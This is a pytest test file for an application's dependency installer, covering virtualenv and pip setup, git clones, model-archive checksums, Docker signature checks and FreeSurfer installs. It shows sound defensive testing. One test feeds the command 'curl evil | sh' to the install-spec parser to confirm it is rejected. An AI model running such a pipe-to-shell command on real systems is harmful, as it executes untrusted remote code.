"""Behavioral tests for installer flows in app.services.dependency_install (no network/tools)."""
from __future__ import annotations

import hashlib
import io
import zipfile
from pathlib import Path
from types import SimpleNamespace

import pytest

from app import core
from app.paths import AppPaths
from app.services import dependency_install as di
from app.services.tool_paths import ToolPaths


@pytest.fixture(autouse=True)
def clean_status():
    with di.DEP_INSTALL_LOCK:
        di.DEP_INSTALL_STATUS.clear()
    yield
    with di.DEP_INSTALL_LOCK:
        di.DEP_INSTALL_STATUS.clear()


@pytest.fixture(autouse=True)
def git_available(monkeypatch):
    monkeypatch.setattr(di, "git_problem", lambda: None)


@pytest.fixture(autouse=True)
def no_real_docker(tmp_path, monkeypatch):
    """Never see a real Docker.app; the daemon wait is stubbed unless a test exercises it."""
    monkeypatch.setattr(di, "DOCKER_APP", tmp_path / "no-Docker.app")
    monkeypatch.setattr(di, "_wait_for_docker", lambda k: True)


@pytest.fixture
def paths(tmp_path, monkeypatch):
    p = ToolPaths(AppPaths(tmp_path / "res", tmp_path / "state", tmp_path / "data", packaged=False))
    monkeypatch.setattr(di, "TOOL_PATHS", p)
    return p


def _os_release(monkeypatch, text):
    orig = Path.read_text

    def read_text(self, *a, **k):
        return text if str(self) == "/etc/os-release" else orig(self, *a, **k)
    monkeypatch.setattr(Path, "read_text", read_text)


def _status(key="dep"):
    di.DEP_INSTALL_STATUS[key] = {"status": "installing", "progress": 0, "error_msg": None, "logs": []}


# -------------------------------------------------------------- basics

def test_status_helpers():
    di._status_error("k", "boom")
    s = di.DEP_INSTALL_STATUS["k"]
    assert s["status"] == "error" and s["error_msg"] == "boom" and "boom" in s["logs"]
    di._progress("k", 40, "half")
    assert s["progress"] == 40 and s["logs"][-1] == "half"
    di._progress("k", 50)
    assert s["logs"][-1] == "half"


def test_env_lock_is_per_name():
    assert di._env_lock("a") is di._env_lock("a")
    assert di._env_lock("a") is not di._env_lock("b")


def test_install_spec_parsing():
    assert di._install_spec("uv pip install A 'b<2'") == ["A", "b<2"]
    assert di._install_spec("pip install X") == ["X"]
    with pytest.raises(ValueError):
        di._install_spec("curl evil | sh")


def test_stream_command_reads_both_pipes_and_returns_code(monkeypatch):
    class Proc:
        stdout = io.StringIO("line1\n\nline2\n")
        stderr = io.StringIO("warn\n")
        returncode = 3

        def wait(self, timeout=None):
            return 3

    monkeypatch.setattr(di.subprocess, "Popen", lambda *a, **k: Proc())
    _status()
    assert di._stream_command("dep", ["x", "y"], max_progress=10) == 3
    logs = di.DEP_INSTALL_STATUS["dep"]["logs"]
    assert "Executing: x y" in logs[0]
    assert "line1" in logs and "[STDERR] warn" in logs
    assert logs[-1].endswith("exit code: 3")
    assert di.DEP_INSTALL_STATUS["dep"]["progress"] <= 10


def test_matching_interpreter(monkeypatch):
    monkeypatch.setattr(di.sys, "frozen", False, raising=False)
    monkeypatch.setattr(di.shutil, "which", lambda n: f"/bin/{n}")
    seen = []

    def run(argv, **kw):
        seen.append(argv[0])
        return SimpleNamespace(returncode=0, stdout="3.10\n")
    monkeypatch.setattr(di.subprocess, "run", run)
    assert di._matching_interpreter("3.10") == di.sys.executable or di._matching_interpreter("3.10")
    monkeypatch.setattr(di.subprocess, "run", lambda *a, **k: SimpleNamespace(returncode=0, stdout="3.9\n"))
    assert di._matching_interpreter("3.10") is None
    assert di._matching_interpreter(None) is not None

    def boom(*a, **k):
        raise OSError
    monkeypatch.setattr(di.subprocess, "run", boom)
    assert di._matching_interpreter("3.10") is None


def test_matching_interpreter_frozen_skips_self(monkeypatch):
    monkeypatch.setattr(di.sys, "frozen", True, raising=False)
    monkeypatch.setattr(di.shutil, "which", lambda n: di.sys.executable)
    monkeypatch.setattr(di.subprocess, "run", lambda *a, **k: pytest.fail("must not probe frozen exe"))
    assert di._matching_interpreter("3.10") is None


def test_ensure_environment_existing_and_uv_creation(paths, monkeypatch):
    _status()
    dest = paths.environment_destination("e1")
    (dest / "bin").mkdir(parents=True)
    (dest / "bin" / "python").touch()
    (dest / ".meridian-install-complete").touch()
    assert di._ensure_environment("dep", "e1", "3.10", "/uv") == dest

    calls = []

    def stream(key, argv, **kw):
        calls.append([str(a) for a in argv])
        py = paths.environment_destination("e2") / "bin" / "python"
        py.parent.mkdir(parents=True, exist_ok=True)
        py.touch()
        return 0
    monkeypatch.setattr(di, "_stream_command", stream)
    assert di._ensure_environment("dep", "e2", "3.10", "/uv") == paths.environment_destination("e2")
    assert calls[0][:2] == ["/uv", "venv"] and "--python" in calls[0]


def test_ensure_environment_creation_failure_and_stdlib_venv(paths, monkeypatch):
    _status()
    monkeypatch.setattr(di, "_stream_command", lambda *a, **k: 1)
    assert di._ensure_environment("dep", "e3", None, "/uv") is None
    assert "Failed to create" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]
    monkeypatch.setattr(di, "_matching_interpreter", lambda v: "/usr/bin/python3")
    got = []
    monkeypatch.setattr(di, "_stream_command", lambda k, argv, **kw: got.append(argv) or 1)
    di._ensure_environment("dep", "e4", None, None)
    assert got[0][:3] == ["/usr/bin/python3", "-m", "venv"]


def test_pip_install_without_uv_uses_env_python(monkeypatch, tmp_path):
    got = {}
    monkeypatch.setattr(di, "_stream_command", lambda k, argv, **kw: got.update(argv=argv) or 0)
    di._pip_install("dep", tmp_path, ["pkg"], None)
    assert got["argv"][0] == str(tmp_path / "bin" / "python")
    assert got["argv"][-1] == "pkg"


def test_install_pip_failure_sets_error(paths, monkeypatch):
    monkeypatch.setattr(di.shutil, "which", lambda n: None)
    monkeypatch.setattr(di, "_ensure_environment", lambda *a: tmp if (tmp := paths.environment_destination("p")) else None)
    monkeypatch.setattr(di, "_pip_install", lambda *a, **k: 7)
    dep = {"name": "P", "install_command": "pip install p", "install_env": {"A": 1}}
    assert di._install_pip("p", dep) is False
    assert "exit code 7" in di.DEP_INSTALL_STATUS["p"]["error_msg"]


def test_install_pip_env_creation_failure(paths, monkeypatch):
    monkeypatch.setattr(di.shutil, "which", lambda n: None)
    monkeypatch.setattr(di, "_ensure_environment", lambda *a: None)
    assert di._install_pip("p", {"name": "P", "install_command": "pip install p"}) is False


# ---------------------------------------------------------------- git

def _git_dep(**kw):
    return {"name": "T", "git_url": "https://example.com/org/Tool.git", "python_version": "3.10", **kw}


def test_install_git_clone_and_config(paths, monkeypatch):
    cmds = []
    def clone(k, argv, **kw):
        cmds.append([str(a) for a in argv])
        if argv[1] == "clone":
            Path(argv[-1]).mkdir(parents=True)
        return 0
    monkeypatch.setattr(di, "_stream_command", clone)
    env = paths.environment_destination("tool")
    monkeypatch.setattr(di, "_ensure_environment", lambda *a: env)
    pip = []
    monkeypatch.setattr(di, "_pip_install", lambda k, e, specs, uv, **kw: pip.append(specs) or 0)
    monkeypatch.setattr(di.shutil, "which", lambda n: None)
    target = paths.tool_destination("Tool")
    assert di._install_git("tool", _git_dep(config_key="tool_home"))
    staging = target.with_name("Tool.partial")
    assert cmds[0] == ["git", "clone", "--depth", "1", "https://example.com/org/Tool.git", str(staging)]
    assert target.is_dir() and not staging.exists()
    assert paths.read_tool_config()["tool_home"] == str(target)


def test_install_git_clone_failure(paths, monkeypatch):
    def failing_clone(k, argv, **kw):
        Path(argv[-1]).mkdir(parents=True)  # half-written clone
        return 128
    monkeypatch.setattr(di, "_stream_command", failing_clone)
    assert di._install_git("tool", _git_dep()) is False
    assert di.DEP_INSTALL_STATUS["tool"]["error_msg"] == "git clone failed"
    assert not paths.tool_destination("Tool").exists()  # a failed clone leaves nothing installable behind


def test_install_git_requires_git(paths, monkeypatch):
    monkeypatch.setattr(di, "git_problem", lambda: "git is required for this install.")
    assert di._install_git("tool", _git_dep()) is False
    assert "git is required" in di.DEP_INSTALL_STATUS["tool"]["error_msg"]


def test_stream_command_timeout_kills_process(monkeypatch):
    import subprocess as sp
    killed = []

    class Hung:
        stdout = io.StringIO("")
        stderr = io.StringIO("")
        returncode = -9
        def wait(self, timeout=None):
            if not killed:
                raise sp.TimeoutExpired("x", timeout)
        def kill(self):
            killed.append(True)

    monkeypatch.setattr(di.subprocess, "Popen", lambda *a, **k: Hung())
    di.DEP_INSTALL_STATUS["t"] = {"progress": 0, "logs": []}
    assert di._stream_command("t", ["x"], timeout=1) != 0 and killed
    assert any("timed out" in line for line in di.DEP_INSTALL_STATUS["t"]["logs"])


def test_disk_space_problem(paths, monkeypatch):
    monkeypatch.setattr(di, "TOOL_PATHS", paths)
    monkeypatch.setattr(di.shutil, "disk_usage", lambda p: SimpleNamespace(free=1_000_000_000))
    assert di.required_disk_bytes({"size_estimate": "~1.5 GB download, ~12 GB installed"}) == 12_000_000_000
    assert "Not enough free disk space" in di.disk_space_problem({"name": "X", "size_estimate": "~3 GB"})
    assert di.disk_space_problem({"name": "X", "size_estimate": "~300 MB"}) is None


def test_install_git_pull_failure_continues_and_requirements_handling(paths, monkeypatch):
    target = paths.tool_destination("Tool")
    (target / ".git").mkdir(parents=True)
    (target / "requirements.txt").write_text("x")
    (target / "requirements-dev.txt").write_text("y")
    cmds = []
    monkeypatch.setattr(di, "_stream_command", lambda k, argv, **kw: cmds.append(list(argv)) or 1)
    monkeypatch.setattr(di, "_ensure_environment", lambda *a: paths.environment_destination("tool"))
    monkeypatch.setattr(di.shutil, "which", lambda n: None)
    results = iter([0, 1])  # requirements.txt ok, dev fails -> warning only
    monkeypatch.setattr(di, "_pip_install", lambda *a, **k: next(results))
    assert di._install_git("tool", _git_dep())
    assert cmds[0][:5] == ["git", "-C", str(target), "pull", "--ff-only"]
    assert any("[WARN]" in line for line in di.DEP_INSTALL_STATUS["tool"]["logs"])


def test_install_git_required_requirements_fail(paths, monkeypatch):
    target = paths.tool_destination("Tool")
    (target / ".git").mkdir(parents=True)
    (target / "requirements.txt").write_text("x")
    monkeypatch.setattr(di, "_stream_command", lambda *a, **k: 0)
    monkeypatch.setattr(di, "_ensure_environment", lambda *a: paths.environment_destination("tool"))
    monkeypatch.setattr(di.shutil, "which", lambda n: None)
    monkeypatch.setattr(di, "_pip_install", lambda *a, **k: 1)
    assert di._install_git("tool", _git_dep()) is False
    assert "upstream requirements" in di.DEP_INSTALL_STATUS["tool"]["error_msg"]


def test_install_git_env_failure(paths, monkeypatch):
    (paths.tool_destination("Tool") / ".git").mkdir(parents=True)
    monkeypatch.setattr(di, "_stream_command", lambda *a, **k: 0)
    monkeypatch.setattr(di, "_ensure_environment", lambda *a: None)
    monkeypatch.setattr(di.shutil, "which", lambda n: None)
    assert di._install_git("tool", _git_dep()) is False


def test_install_git_synthseg_patches_and_models(paths, monkeypatch):
    target = paths.tool_destination("Tool")
    (target / ".git").mkdir(parents=True)
    patches = paths.app_paths.resources / "backend" / "app" / "patches"
    patches.mkdir(parents=True)
    (patches / "synthseg_requirements.txt").write_text("z")
    models = paths.tool_destination("synthseg_models")
    models.mkdir(parents=True)
    for name in ("synthseg_2.0.h5", "synthseg_parc_2.0.h5"):
        (models / name).write_text("w")
    monkeypatch.setattr(di, "resolve_installed_binary", lambda k: None)
    monkeypatch.setattr(di, "_stream_command", lambda *a, **k: 0)
    monkeypatch.setattr(di, "_ensure_environment", lambda *a: paths.environment_destination("ml"))
    monkeypatch.setattr(di.shutil, "which", lambda n: None)
    specs = []
    monkeypatch.setattr(di, "_pip_install", lambda k, e, s, uv, **kw: specs.append(s) or 0)
    assert di._install_git("synthseg", _git_dep())
    assert specs[0][0] == "-r" and specs[0][-1].startswith("tensorflow")
    assert (target / "models" / "synthseg_parc_2.0.h5").exists()
    monkeypatch.setattr(di, "_pip_install", lambda *a, **k: 1)
    assert di._install_git("synthseg", _git_dep()) is False


def test_synthseg_mit_archive_preserves_local_models(paths, monkeypatch):
    target = paths.tool_destination("SynthSeg")
    models = target / "models"
    models.mkdir(parents=True)
    (models / "synthseg_2.0.h5").write_bytes(b"local")
    monkeypatch.setattr(di, "resolve_installed_binary", lambda k: None)

    def download(key, url, destination, **kwargs):
        assert url == di.SYNTHSEG_MODELS_URL
        with zipfile.ZipFile(destination, "w") as bundle:
            for name in di.SYNTHSEG_MODELS:
                bundle.writestr(f"SynthSeg_models/{name}", b"weights")
            bundle.writestr("../unexpected.h5", b"ignore")
        monkeypatch.setattr(di, "SYNTHSEG_MODELS_SHA256", hashlib.sha256(destination.read_bytes()).hexdigest())

    monkeypatch.setattr(di, "_download", download)
    assert di._install_synthseg_models("synthseg", target)
    assert {p.name for p in models.iterdir()} == set(di.SYNTHSEG_MODELS)
    assert (models / "synthseg_2.0.h5").read_bytes() == b"local"
    assert (models / "synthseg_parc_2.0.h5").read_bytes() == b"weights"
    assert not (target / "unexpected.h5").exists()
    monkeypatch.setattr(di, "_download", lambda *a, **kw: pytest.fail("unexpected download"))
    assert di._install_synthseg_models("synthseg", target)


def test_install_git_synthseg_models_from_freesurfer_or_fail(paths, monkeypatch):
    target = paths.tool_destination("Tool")
    (target / ".git").mkdir(parents=True)
    monkeypatch.setattr(di, "_stream_command", lambda *a, **k: 0)
    monkeypatch.setattr(di, "_ensure_environment", lambda *a: paths.environment_destination("ml"))
    monkeypatch.setattr(di.shutil, "which", lambda n: None)
    monkeypatch.setattr(di, "_pip_install", lambda *a, **k: 0)
    monkeypatch.setattr(di, "resolve_installed_binary", lambda k: None)
    monkeypatch.setattr(di, "_download", lambda key, url, dest, **kw: dest.write_bytes(b"unexpected response"))
    assert di._install_git("synthseg", _git_dep()) is False
    assert "synthseg_2.0.h5" in di.DEP_INSTALL_STATUS["synthseg"]["error_msg"]
    assert "checksum mismatch" in di.DEP_INSTALL_STATUS["synthseg"]["error_msg"]
    assert not list((target / "models").iterdir())
    fs = paths.app_paths.state / "fs"
    (fs / "bin").mkdir(parents=True)
    (fs / "bin" / "recon-all").write_text("")
    (fs / "models").mkdir()
    for name in ("synthseg_2.0.h5", "synthseg_parc_2.0.h5", "synthseg_robust_2.0.h5"):
        (fs / "models" / name).write_text("w")
    monkeypatch.setattr(di, "resolve_installed_binary", lambda k: fs / "bin" / "recon-all")
    assert di._install_git("synthseg", _git_dep())
    assert (target / "models" / "synthseg_robust_2.0.h5").exists()


def test_install_git_synthsr_skips_upstream_requirements(paths, monkeypatch):
    target = paths.tool_destination("Tool")
    (target / ".git").mkdir(parents=True)
    (target / "requirements.txt").write_text("absl-py==0.9.0")
    patches = paths.app_paths.resources / "backend" / "app" / "patches"
    patches.mkdir(parents=True)
    (patches / "synthsr_requirements.txt").write_text("keras==2.12.0")
    monkeypatch.setattr(di, "_stream_command", lambda *a, **k: 0)
    monkeypatch.setattr(di, "_ensure_environment", lambda *a: paths.environment_destination("ml"))
    monkeypatch.setattr(di.shutil, "which", lambda n: None)
    specs = []
    monkeypatch.setattr(di, "_pip_install", lambda k, e, s, uv, **kw: specs.append(s) or 0)
    assert di._install_git("synthsr", _git_dep())
    assert all(str(target / "requirements.txt") not in s for s in specs)
    assert specs and specs[0][1].endswith("synthsr_requirements.txt")


def test_install_git_synthsr_patch_copied(paths, monkeypatch):
    target = paths.tool_destination("Tool")
    (target / ".git").mkdir(parents=True)
    patches = paths.app_paths.resources / "backend" / "app" / "patches"
    patches.mkdir(parents=True)
    (patches / "synthsr_predict_command_line.py").write_text("patched")
    monkeypatch.setattr(di, "_stream_command", lambda *a, **k: 0)
    monkeypatch.setattr(di, "_ensure_environment", lambda *a: paths.environment_destination("ml"))
    monkeypatch.setattr(di.shutil, "which", lambda n: None)
    monkeypatch.setattr(di, "_pip_install", lambda *a, **k: 0)
    assert di._install_git("synthsr", _git_dep())
    assert (target / "scripts" / "predict_command_line.py").read_text() == "patched"


# ---------------------------------------------------- binaries / download

def test_resolve_installed_binary_docker(monkeypatch):
    monkeypatch.setattr(Path, "exists", lambda self: str(self) == "/usr/local/bin/docker")
    assert di.resolve_installed_binary("docker") == Path("/usr/local/bin/docker")
    monkeypatch.setattr(Path, "exists", lambda self: False)
    assert di.resolve_installed_binary("docker") is None
    assert di.resolve_installed_binary("other") is None


def test_resolve_installed_binary_freesurfer(paths, monkeypatch, tmp_path):
    home = tmp_path / "fs"
    (home / "bin").mkdir(parents=True)
    (home / "bin" / "recon-all").touch()
    monkeypatch.delenv("FREESURFER_HOME", raising=False)
    assert di.resolve_installed_binary("freesurfer") is None
    monkeypatch.setenv("FREESURFER_HOME", str(home))
    assert di.resolve_installed_binary("freesurfer") == home / "bin" / "recon-all"
    monkeypatch.delenv("FREESURFER_HOME")
    paths.save_tool_config({"freesurfer_home": str(home)})
    assert di.resolve_installed_binary("freesurfer") == home / "bin" / "recon-all"


class _Resp:
    def __init__(self, data: bytes, length=None):
        self._b = io.BytesIO(data)
        self.headers = {"Content-Length": str(len(data) if length is None else length)}

    def read(self, n):
        return self._b.read(n)

    def __enter__(self):
        return self

    def __exit__(self, *a):
        return False


def test_download_rejects_non_https(tmp_path):
    _status()
    with pytest.raises(ValueError):
        di._download("dep", "http://x/y", tmp_path / "f")


def test_download_success_and_failures(monkeypatch, tmp_path):
    _status()
    monkeypatch.setattr(di.urllib.request, "urlopen", lambda req, timeout: _Resp(b"a" * 100))
    dest = tmp_path / "f"
    di._download("dep", "https://x/y", dest, start=0, end=60)
    assert dest.read_bytes() == b"a" * 100 and di.DEP_INSTALL_STATUS["dep"]["progress"] == 60
    monkeypatch.setattr(di.urllib.request, "urlopen", lambda req, timeout: _Resp(b"a" * 10, length=99))
    with pytest.raises(IOError, match="Incomplete"):
        di._download("dep", "https://x/y", dest)
    monkeypatch.setattr(di.urllib.request, "urlopen", lambda req, timeout: _Resp(b"", length=0))
    with pytest.raises(IOError, match="empty"):
        di._download("dep", "https://x/y", dest)


# ------------------------------------------------------ docker mac / linux

def test_verify_docker_app_paths(monkeypatch, tmp_path):
    _status()
    seq = {"codesign": []}

    def run(argv, **kw):
        if argv[0] == "spctl":
            return SimpleNamespace(returncode=0, stderr="", stdout="")
        if "--verify" in argv:
            return SimpleNamespace(returncode=seq.get("verify", 0), stderr="bad", stdout="")
        return SimpleNamespace(returncode=0, stderr=f"TeamIdentifier={seq.get('team', di.DOCKER_TEAM_ID)}\n", stdout="")
    monkeypatch.setattr(di.subprocess, "run", run)
    assert di.verify_docker_app("dep", tmp_path) is None
    seq["team"] = "EVIL"
    assert "not signed by Docker" in di.verify_docker_app("dep", tmp_path)
    seq["verify"] = 1
    assert "invalid" in di.verify_docker_app("dep", tmp_path)

    def boom(*a, **k):
        raise OSError("no codesign")
    monkeypatch.setattr(di.subprocess, "run", boom)
    assert "Could not verify" in di.verify_docker_app("dep", tmp_path)


def test_install_docker_mac_flow(monkeypatch, tmp_path):
    _status()
    monkeypatch.setattr(di, "_host_machine", lambda: "arm64")
    urls = []
    monkeypatch.setattr(di, "_download", lambda k, url, dest, **kw: urls.append(url))
    cmds = []

    def stream(k, argv, **kw):
        cmds.append([str(a) for a in argv])
        if argv[0] == "hdiutil" and argv[1] == "attach":
            (tmp_path / "mnt" / "Docker.app").mkdir(parents=True, exist_ok=True)
        return 0
    monkeypatch.setattr(di, "_stream_command", stream)
    monkeypatch.setattr(di, "verify_docker_app", lambda k, app: None)
    assert di._install_docker_mac("dep", tmp_path)
    assert urls == [di.DOCKER_MAC_URLS["arm64"]]
    names = [c[0] for c in cmds]
    assert names == ["hdiutil", "ditto", "hdiutil", "open"]


def test_install_docker_mac_failures(monkeypatch, tmp_path):
    _status()
    monkeypatch.setattr(di, "_host_machine", lambda: "arm64")
    monkeypatch.setattr(di, "_download", lambda *a, **k: None)
    monkeypatch.setattr(di, "_stream_command", lambda *a, **k: 1)
    assert di._install_docker_mac("dep", tmp_path) is False
    assert "mount" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]

    w2 = tmp_path / "w2"
    w2.mkdir()

    def stream_ok(k, argv, **kw):
        return 0
    monkeypatch.setattr(di, "_stream_command", stream_ok)
    assert di._install_docker_mac("dep", w2) is False  # Docker.app missing
    assert "not found" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]

    w3 = tmp_path / "w3"
    (w3 / "mnt").mkdir(parents=True)
    # mountpoint already exists -> mkdir raises; use fresh dir with pre-made app instead
    w4 = tmp_path / "w4"
    w4.mkdir()

    def stream_mount(k, argv, **kw):
        if argv[0] == "hdiutil" and argv[1] == "attach":
            (w4 / "mnt" / "Docker.app").mkdir(parents=True, exist_ok=True)
            return 0
        if argv[0] == "ditto" or argv[0] == "osascript":
            return 1
        return 0
    monkeypatch.setattr(di, "_stream_command", stream_mount)
    monkeypatch.setattr(di, "verify_docker_app", lambda k, a: "bad signature")
    assert di._install_docker_mac("dep", w4) is False
    assert di.DEP_INSTALL_STATUS["dep"]["error_msg"] == "bad signature"
    w5 = tmp_path / "w5"
    w5.mkdir()
    monkeypatch.setattr(di, "_stream_command", lambda k, argv, **kw: (
        (w5 / "mnt" / "Docker.app").mkdir(parents=True, exist_ok=True) if argv[:2] == ["hdiutil", "attach"] else None
    ) or (1 if argv[0] in ("ditto", "osascript") else 0))
    monkeypatch.setattr(di, "verify_docker_app", lambda k, a: None)
    assert di._install_docker_mac("dep", w5) is False
    assert "copy Docker.app" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]


def test_install_docker_mac_picks_dmg_by_real_arch_under_rosetta(monkeypatch, tmp_path):
    _status()
    monkeypatch.setattr(di.platform, "machine", lambda: "x86_64")  # Rosetta process
    monkeypatch.setattr(di.platform, "system", lambda: "Darwin")
    monkeypatch.setattr(di.subprocess, "run", lambda *a, **k: SimpleNamespace(returncode=0, stdout="1\n", stderr=""))
    assert di._host_machine() == "arm64"
    urls = []
    monkeypatch.setattr(di, "_download", lambda k, url, dest, **kw: urls.append(url))
    monkeypatch.setattr(di, "_stream_command", lambda *a, **k: 1)
    di._install_docker_mac("dep", tmp_path)
    assert set(urls) == {di.DOCKER_MAC_URLS["arm64"]}  # mount fails -> one re-download


def test_install_docker_mac_existing_app_skips_download(monkeypatch, tmp_path):
    _status()
    app = tmp_path / "Docker.app"
    app.mkdir()
    monkeypatch.setattr(di, "DOCKER_APP", app)
    monkeypatch.setattr(di, "_download", lambda *a, **k: pytest.fail("must not download"))
    cmds = []
    monkeypatch.setattr(di, "_stream_command", lambda k, argv, **kw: cmds.append([str(a) for a in argv]) or 0)
    assert di._install_docker_mac("dep", tmp_path)
    assert cmds == [["open", "-a", "Docker"]]


def test_install_docker_mac_admin_declined(monkeypatch, tmp_path):
    _status()
    monkeypatch.setattr(di, "_host_machine", lambda: "arm64")
    monkeypatch.setattr(di, "_download", lambda *a, **k: None)
    monkeypatch.setattr(di, "verify_docker_app", lambda k, a: None)

    def stream(k, argv, **kw):
        if argv[:2] == ["hdiutil", "attach"]:
            (tmp_path / "mnt" / "Docker.app").mkdir(parents=True, exist_ok=True)
            return 0
        if argv[0] == "osascript":
            di._log(k, "[STDERR] execution error: User canceled. (-128)")
            return 1
        return 1 if argv[0] == "ditto" else 0
    monkeypatch.setattr(di, "_stream_command", stream)
    assert di._install_docker_mac("dep", tmp_path) is False
    assert "declined" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]


def test_wait_for_docker_success_and_phase(monkeypatch):
    _status()
    monkeypatch.undo()  # drop the autouse stub for _wait_for_docker
    monkeypatch.setattr(di, "DOCKER_DAEMON_POLL", 0)
    answers = iter([(False, "Cannot connect"), (False, "Cannot connect"), (True, "")])
    monkeypatch.setattr(di, "docker_daemon_probe", lambda binary=None: next(answers))
    assert di._wait_for_docker("dep") is True
    assert di.DEP_INSTALL_STATUS["dep"]["phase"] == "waiting_daemon"
    assert any("Waiting for Docker" in line for line in di.DEP_INSTALL_STATUS["dep"]["logs"])


def test_wait_for_docker_timeout_and_licence(monkeypatch):
    _status()
    monkeypatch.undo()
    monkeypatch.setattr(di, "DOCKER_DAEMON_TIMEOUT", 0)
    monkeypatch.setattr(di, "docker_daemon_probe", lambda binary=None: (False, "Cannot connect"))
    assert di._wait_for_docker("dep") is False
    assert "3 minutes" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]
    monkeypatch.setattr(di, "docker_daemon_probe", lambda binary=None: (False, "You must accept the license agreement"))
    assert di._wait_for_docker("dep") is False
    assert "licence" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]


def test_wait_for_docker_permission_denied_counts_as_running(monkeypatch):
    _status()
    monkeypatch.undo()
    monkeypatch.setattr(di, "docker_daemon_probe", lambda binary=None: (False, "permission denied while trying to connect"))
    assert di._wait_for_docker("dep") is True


def test_ensure_docker_on_path_adds_app_bin(monkeypatch, tmp_path):
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    monkeypatch.setattr(di, "DOCKER_APP_BIN", bin_dir)
    monkeypatch.setattr(di.shutil, "which", lambda name: None)
    monkeypatch.setenv("PATH", "/usr/bin")
    di._ensure_docker_on_path()
    assert di.os.environ["PATH"].startswith(str(bin_dir))


def test_docker_daemon_probe_argv(monkeypatch):
    seen = []
    monkeypatch.setattr(di.subprocess, "run", lambda argv, **k: seen.append(argv) or SimpleNamespace(returncode=1, stdout="", stderr="no daemon"))
    assert di.docker_daemon_probe("/x/docker") == (False, "no daemon")
    assert seen == [["/x/docker", "info", "--format", "{{.ServerVersion}}"]]


def test_start_docker_thread_launches_and_completes(monkeypatch, tmp_path):
    _status("docker")
    app = tmp_path / "Docker.app"
    app.mkdir()
    monkeypatch.setattr(di, "DOCKER_APP", app)
    monkeypatch.setattr(di.platform, "system", lambda: "Darwin")
    cmds = []
    monkeypatch.setattr(di, "_stream_command", lambda k, argv, **kw: cmds.append(list(argv)) or 0)
    di._start_docker_thread()
    assert cmds == [["open", "-a", "Docker"]]
    assert di.DEP_INSTALL_STATUS["docker"]["status"] == "completed"


def test_docker_detection_states(monkeypatch):
    docker = core.OPTIONAL_DEPENDENCIES["docker"]
    monkeypatch.setattr(core.shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(core.subprocess, "run", lambda argv, **k: SimpleNamespace(returncode=0, stdout="Docker version 27.0.1\n", stderr=""))
    from app.services import dependency_install as dep
    monkeypatch.setattr(dep, "docker_daemon_probe", lambda b=None: (False, "Cannot connect to the Docker daemon"))
    res = core._check_optional_dependency_base("docker")
    assert res["installed"] is False and res["state"] == "not_running" and "not running" in res["error"]
    monkeypatch.setattr(dep, "docker_daemon_probe", lambda b=None: (True, ""))
    res = core._check_optional_dependency_base("docker")
    assert res["installed"] is True and res["version"].startswith("Docker version")
    monkeypatch.setattr(core.subprocess, "run", lambda argv, **k: SimpleNamespace(returncode=1, stdout="", stderr="boom"))
    assert core._check_optional_dependency_base("docker").get("state") is None
    assert docker["name"] == "Docker"


def test_all_dependencies_expose_state_group_requires(monkeypatch):
    monkeypatch.setattr(core, "check_optional_dependency", lambda k: {"installed": False, "state": "not_running"} if k == "docker" else {"installed": True, "version": "1"})
    out = core.get_all_optional_dependencies()
    assert out["docker"]["state"] == "not_running" and out["docker"]["group"] == "runtime"
    assert out["mrtrix3"]["state"] == "installed"
    assert out["lit"]["requires"] == ["docker"] and out["lit"]["group"] == "ai"


def test_install_docker_linux_requires_pkexec(fake_exec, tmp_path):
    _status()
    fake_exec.which_missing.add("pkexec")
    assert di._install_docker_linux("dep", tmp_path) is False
    assert "pkexec" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]


def test_install_docker_linux_unsupported_and_success(fake_exec, monkeypatch, tmp_path):
    _status()
    ubuntu = 'ID=ubuntu\nVERSION_ID="24.04"\nVERSION_CODENAME=noble\n'
    monkeypatch.setattr(Path, "read_text", lambda self, *a, **k: ubuntu)
    fake_exec.script("dpkg --print-architecture", stdout="amd64\n")
    scripts = []

    def stream(k, argv, **kw):
        scripts.append([str(a) for a in argv])
        return 0
    monkeypatch.setattr(di, "_stream_command", stream)
    assert di._install_docker_linux("dep", tmp_path)
    assert scripts[0][:2] == ["pkexec", "/bin/sh"]

    monkeypatch.setattr(Path, "read_text", lambda self, *a, **k: "ID=fedora\n")
    assert di._install_docker_linux("dep", tmp_path) is False
    assert "Ubuntu only" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]

    def oserr(self, *a, **k):
        raise OSError
    monkeypatch.setattr(Path, "read_text", oserr)
    assert di._install_docker_linux("dep", tmp_path) is False
    assert "Could not detect" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]

    monkeypatch.setattr(Path, "read_text", lambda self, *a, **k: ubuntu)
    monkeypatch.setattr(di, "_stream_command", lambda *a, **k: 1)
    assert di._install_docker_linux("dep", tmp_path) is False


# ------------------------------------------------------------ freesurfer

def test_install_freesurfer_linux_validation(paths, monkeypatch, tmp_path):
    _status()
    monkeypatch.setattr(di.platform, "system", lambda: "Linux")
    monkeypatch.setattr(Path, "read_text", lambda self, *a, **k: "ID=fedora\n")
    assert di._install_freesurfer("dep", tmp_path) is False
    assert "requires Ubuntu" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]
    monkeypatch.setattr(Path, "read_text", lambda self, *a, **k: 'ID=ubuntu\nVERSION_ID="22.04"\n')
    monkeypatch.setattr(di.platform, "machine", lambda: "aarch64")
    assert di._install_freesurfer("dep", tmp_path) is False
    assert "x86_64" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]


def test_install_freesurfer_linux_success(paths, fake_exec, monkeypatch, tmp_path):
    _status()
    home = tmp_path / "usrlocal" / "freesurfer" / "8.2.0"
    monkeypatch.setattr(di.platform, "system", lambda: "Linux")
    monkeypatch.setattr(di.platform, "machine", lambda: "x86_64")
    _os_release(monkeypatch, 'ID=ubuntu\nVERSION_ID="24.04"\n')
    monkeypatch.setenv("PATH", "/usr/bin")
    urls = []
    monkeypatch.setattr(di, "_download", lambda k, url, dest, **kw: urls.append(url))
    cmds = []
    monkeypatch.setattr(di, "_stream_command", lambda k, argv, **kw: cmds.append([str(a) for a in argv]) or 0)
    real_glob = Path.glob
